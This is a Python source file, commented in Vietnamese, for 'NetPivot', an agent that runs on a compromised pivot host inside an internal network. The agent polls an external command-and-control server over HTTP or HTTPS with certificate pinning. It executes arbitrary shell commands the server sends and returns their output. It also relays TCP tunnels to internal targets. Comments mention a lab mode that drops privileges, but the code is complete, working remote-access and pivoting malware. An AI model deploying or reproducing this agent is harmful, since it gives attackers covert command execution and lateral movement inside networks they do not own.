#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Agent NetPivot chạy trên pivot host (bên trong mạng nội bộ).

Agent KHÔNG mở cổng lắng nghe. Nó chủ động mở một kết nối HTTP/HTTPS tới C2
và giữ kết nối đó ở chế độ keep-alive; mỗi request là một lần "poll":

    POST /agent/poll   (header X-Agent-Token)
    {"sid", "rx": [frame...], "results": [task_result...]}
 -> {"tasks": [...], "tx": [frame...]}

Server có thể giữ request tới PIVOT_HOLD giây (long-poll) và trả ngay khi có
frame/task. Vì vậy agent không cần sleep khi rảnh.

Tunnel: mỗi tunnel (cid) có một writer thread đẩy dữ liệu proxy->target vào
socket đích và một reader thread đọc target->proxy vào hàng đợi. Nhờ vậy vòng
poll không bao giờ bị chặn bởi một target chậm.

Hỗ trợ HTTPS: xác thực CA (PIVOT_CA) + kiểm tra hostname + certificate
pinning theo SHA-256 DER (PIVOT_PIN). Chỉ dùng thư viện chuẩn Python.
"""
from __future__ import annotations

import contextlib
import hashlib
import hmac
import http.client
import json
import os
import queue
import socket
import ssl
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (os.path.dirname(_HERE), _HERE):
    if _p not in sys.path:
        sys.path.insert(0, _p)
try:
    from tunnel.common import CHUNK, TOKEN, b64d, b64e  # noqa: E402
except ImportError:  # khi chỉ thư mục tunnel/ được mount
    from common import CHUNK, TOKEN, b64d, b64e  # noqa: F401

C2_URL = os.environ.get("PIVOT_C2", "http://127.0.0.1:8080")
POLL_DELAY = float(os.environ.get("PIVOT_POLL", "0"))       # giây nghỉ khi server KHÔNG long-poll
ERROR_BACKOFF = float(os.environ.get("PIVOT_BACKOFF", "0.5"))
RX_BYTES = int(os.environ.get("PIVOT_MAX_BYTES", str(512 * 1024)))
EXEC_ENABLED = os.environ.get("PIVOT_EXEC", "1") == "1"
CA_FILE = os.environ.get("PIVOT_CA", "")
EXPECTED_PIN = os.environ.get("PIVOT_PIN", "").strip().lower()
INSECURE = os.environ.get("PIVOT_INSECURE", "0") == "1"   # chỉ phục vụ thí nghiệm bị chặn chứng chỉ
HTTP_TIMEOUT = 35.0
IN_CONTAINER = os.environ.get("PIVOT_UNPRIV", "0") == "1"   # lab: hạ quyền lệnh task xuống nobody


# Lab: chạy lệnh dưới UID nobody (65534) trong cùng network namespace của tiến trình agent
_UNPRIV_PY = r"""
import os, sys
os.setgid(65534)
os.setuid(65534)
os.execvp("sh", ["sh", "-c", sys.argv[1]])
"""


class Rejected(Exception):
    """Server trả 404: sai token hoặc sai endpoint -> dừng agent."""


def _ssl_context() -> ssl.SSLContext:
    ctx = ssl.create_default_context(cafile=CA_FILE or None)
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    if INSECURE:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    return ctx


class PinnedHTTPSConnection(http.client.HTTPSConnection):
    """HTTPSConnection kiểm thêm vân tay SHA-256 của certificate leaf."""

    def __init__(self, *args, pin: str = "", **kwargs):
        super().__init__(*args, **kwargs)
        self._pin = pin

    def connect(self):
        super().connect()
        if not self._pin:
            return
        der = self.sock.getpeercert(binary_form=True) or b""
        got = hashlib.sha256(der).hexdigest()
        if not hmac.compare_digest(got, self._pin):
            self.close()
            raise ssl.SSLError("certificate pin mismatch")


class C2Session:
    """Một kết nối HTTP/HTTPS keep-alive; tự tạo lại khi bị đứt."""

    def __init__(self, url: str):
        parts = urllib.parse.urlsplit(url)
        if parts.scheme not in ("http", "https") or not parts.hostname:
            raise ValueError(f"PIVOT_C2 không hợp lệ: {url}")
        self.tls = parts.scheme == "https"
        self.host = parts.hostname
        self.port = parts.port or (443 if self.tls else 80)
        self.prefix = parts.path.rstrip("/")
        self.conn: http.client.HTTPConnection | None = None
        self.ctx = _ssl_context() if self.tls else None

    def _new_conn(self) -> http.client.HTTPConnection:
        if self.tls:
            assert self.ctx is not None
            return PinnedHTTPSConnection(
                self.host, self.port, context=self.ctx, timeout=HTTP_TIMEOUT, pin=EXPECTED_PIN
            )
        return http.client.HTTPConnection(self.host, self.port, timeout=HTTP_TIMEOUT)

    def close(self):
        if self.conn is not None:
            with contextlib.suppress(Exception):
                self.conn.close()
            self.conn = None

    def post_json(self, path: str, obj: dict) -> dict:
        raw = json.dumps(obj, separators=(",", ":")).encode()
        err: Exception | None = None
        for _ in range(2):
            try:
                if self.conn is None:
                    self.conn = self._new_conn()
                self.conn.request(
                    "POST",
                    self.prefix + path,
                    body=raw,
                    headers={
                        "Content-Type": "application/json",
                        "X-Agent-Token": TOKEN,
                        "Connection": "keep-alive",
                    },
                )
                resp = self.conn.getresponse()
                data = resp.read()
                if resp.status == 404:
                    self.close()
                    raise Rejected()
                if resp.status != 200:
                    self.close()
                    raise http.client.HTTPException(f"HTTP {resp.status}")
                if resp.will_close:
                    self.close()
                return json.loads(data.decode())
            except Rejected:
                raise
            except (http.client.HTTPException, OSError, ssl.SSLError, ValueError) as exc:
                err = exc
                self.close()
        raise RuntimeError(f"mất kết nối tới C2: {err}")


class Tunnel:
    """Một tunnel TCP tới target (được yêu cầu bởi frame 'open' của proxy)."""

    def __init__(self, cid: str, target: str, port: int):
        self.cid = cid
        self.target = target
        self.port = port
        self.lock = threading.Lock()
        self.cv = threading.Condition(self.lock)
        self.send_q: list[bytes] = []     # proxy -> target chờ writer đẩy đi
        self.in_eof = False               # proxy đã gửi e=1
        self.out_q: list[bytes] = []      # target -> proxy chờ gửi lên
        self.out_eof = False              # target đã đóng chiều gửi
        self.out_eof_sent = False
        self.closed = False
        self.error = ""
        self.sock: socket.socket | None = None
        try:
            self.sock = socket.create_connection((target, port), timeout=10)
            self.sock.settimeout(None)
        except OSError as exc:
            self.error = f"connect failed: {exc}"
            self.out_eof = True
            self.closed = True
            return
        threading.Thread(target=self._writer, daemon=True).start()
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        assert self.sock is not None
        try:
            while True:
                chunk = self.sock.recv(CHUNK)
                if not chunk:
                    break
                with self.lock:
                    self.out_q.append(chunk)
        except OSError:
            pass
        finally:
            with self.cv:
                self.out_eof = True
                self.cv.notify_all()

    def _writer(self):
        assert self.sock is not None
        while True:
            chunk = None
            do_eof = False
            with self.cv:
                while not self.send_q and not self.in_eof and not self.closed:
                    self.cv.wait()
                if self.closed:
                    return
                if self.send_q:
                    chunk = self.send_q.pop(0)
                elif self.in_eof:
                    do_eof = True
            if chunk is not None:
                try:
                    self.sock.sendall(chunk)
                except OSError:
                    self.close()
                    return
            elif do_eof:
                with contextlib.suppress(OSError):
                    self.sock.shutdown(socket.SHUT_WR)
                return

    def feed(self, data: bytes, eof: bool):
        with self.cv:
            if self.closed:
                return
            if data:
                self.send_q.append(data)
            if eof:
                self.in_eof = True
            self.cv.notify_all()

    def take(self, budget: int) -> tuple[list[bytes], bool, str, bool]:
        """Lấy tối đa budget byte target->proxy; trả (chunks, ended, err, closed)."""
        with self.lock:
            chunks: list[bytes] = []
            left = budget
            while self.out_q and left > 0:
                chunk = self.out_q.pop(0)
                chunks.append(chunk)
                left -= len(chunk)
            ended = self.out_eof and not self.out_q and not self.out_eof_sent
            if ended:
                self.out_eof_sent = True
            err, self.error = self.error, ""
            closed = self.closed
        return chunks, ended, err, closed

    def close(self):
        with self.cv:
            if self.closed:
                return
            self.closed = True
            self.cv.notify_all()
        if self.sock is not None:
            with contextlib.suppress(OSError):
                self.sock.close()


class Agent:
    def __init__(self):
        if not TOKEN:                  # thiếu PIVOT_TOKEN -> dừng ngay, không gửi poll
            raise SystemExit("[agent] thiếu PIVOT_TOKEN")
        self.sid = os.environ.get("PIVOT_SID", socket.gethostname())
        self.c2 = C2Session(C2_URL)
        self.tunnels: dict[str, Tunnel] = {}
        self.results: list[dict] = []
        self.lock = threading.Lock()
        self.alive = True
        self.rejected = False

    # -------------------- thực thi task lệnh --------------------
    def run_task(self, task: dict):
        tid = task.get("id", "?")
        if not EXEC_ENABLED:
            with self.lock:
                self.results.append({"id": tid, "out": "exec tắt (PIVOT_EXEC=0)", "rc": 126})
            return

        def _work():
            try:
                # Lab (PIVOT_UNPRIV=1): hạ quyền xuống nobody trước khi exec lệnh task.
                # Trên host thật: chạy lệnh trực tiếp bằng shell của user đang chạy agent.
                if IN_CONTAINER:
                    drv = [sys.executable, "-c", _UNPRIV_PY, task.get("cmd", "")]
                    proc = subprocess.run(drv, capture_output=True, timeout=10)
                else:
                    proc = subprocess.run(task.get("cmd", ""), shell=True, capture_output=True, timeout=10)
                out = (proc.stdout + proc.stderr).decode("utf-8", errors="replace")
                rc = proc.returncode
            except subprocess.TimeoutExpired:
                out, rc = "timeout 10s", 124
            except Exception as exc:  # noqa: BLE001
                out, rc = f"lỗi thực thi: {exc}", 125
            with self.lock:
                self.results.append({"id": tid, "out": out[-4000:], "rc": rc})

        threading.Thread(target=_work, daemon=True).start()

    # -------------------- frame từ server --------------------
    def handle_tx(self, frames: list[dict]):
        for f in frames:
            cid = f.get("cid", "")
            cmd = f.get("cmd")
            if cmd == "open":
                if cid not in self.tunnels:
                    self.tunnels[cid] = Tunnel(cid, f.get("host", ""), int(f.get("port", 0) or 0))
                continue
            tun = self.tunnels.get(cid)
            if cmd == "close":
                if tun is not None:
                    tun.close()
                    self.tunnels.pop(cid, None)
                continue
            if cmd not in (None, "data"):
                continue
            if tun is None:
                continue
            data = b64d(f["d"]) if f.get("d") else b""
            tun.feed(data, bool(f.get("e")))

    # -------------------- gom frame agent -> server --------------------
    def collect_rx(self) -> tuple[list[dict], int]:
        frames: list[dict] = []
        budget = RX_BYTES
        for cid, tun in list(self.tunnels.items()):
            if budget <= 0:
                break
            chunks, ended, err, closed = tun.take(budget)
            for chunk in chunks:
                frames.append({"cid": cid, "d": b64e(chunk)})
                budget -= len(chunk)
            if err:
                frames.append({"cid": cid, "e": 1, "err": err})
            if ended and not err:
                frames.append({"cid": cid, "e": 1})
            if closed and ended:
                tun.close()
                self.tunnels.pop(cid, None)
        return frames, budget

    def poll_once(self) -> bool:
        """Một vòng poll. Trả về True nếu vừa có dữ liệu/task (nên poll tiếp ngay)."""
        with self.lock:
            results, self.results = self.results, []
        rx, _ = self.collect_rx()
        body = {"sid": self.sid, "rx": rx, "results": results}
        payload = self.c2.post_json("/agent/poll", body)
        tasks = payload.get("tasks", [])
        tx = payload.get("tx", [])
        for task in tasks:
            self.run_task(task)
        self.handle_tx(tx)
        return bool(payload.get("more") or tx or tasks or rx)

    def loop(self):
        while self.alive:
            try:
                busy = self.poll_once()
            except Rejected:
                self.rejected = True
                self.alive = False
                break
            except Exception:  # noqa: BLE001  mất mạng -> lùi lại rồi poll tiếp
                time.sleep(ERROR_BACKOFF)
                continue
            if not busy and POLL_DELAY > 0:
                time.sleep(POLL_DELAY)


if __name__ == "__main__":
    agent = Agent()
    print(f"[agent] sid={agent.sid} c2={C2_URL} pin={'yes' if EXPECTED_PIN else 'no'} "
          f"poll_delay={POLL_DELAY}s", flush=True)
    try:
        agent.loop()
    except KeyboardInterrupt:
        pass
    if agent.rejected:
        print("[agent] token sai -> dừng.", flush=True)
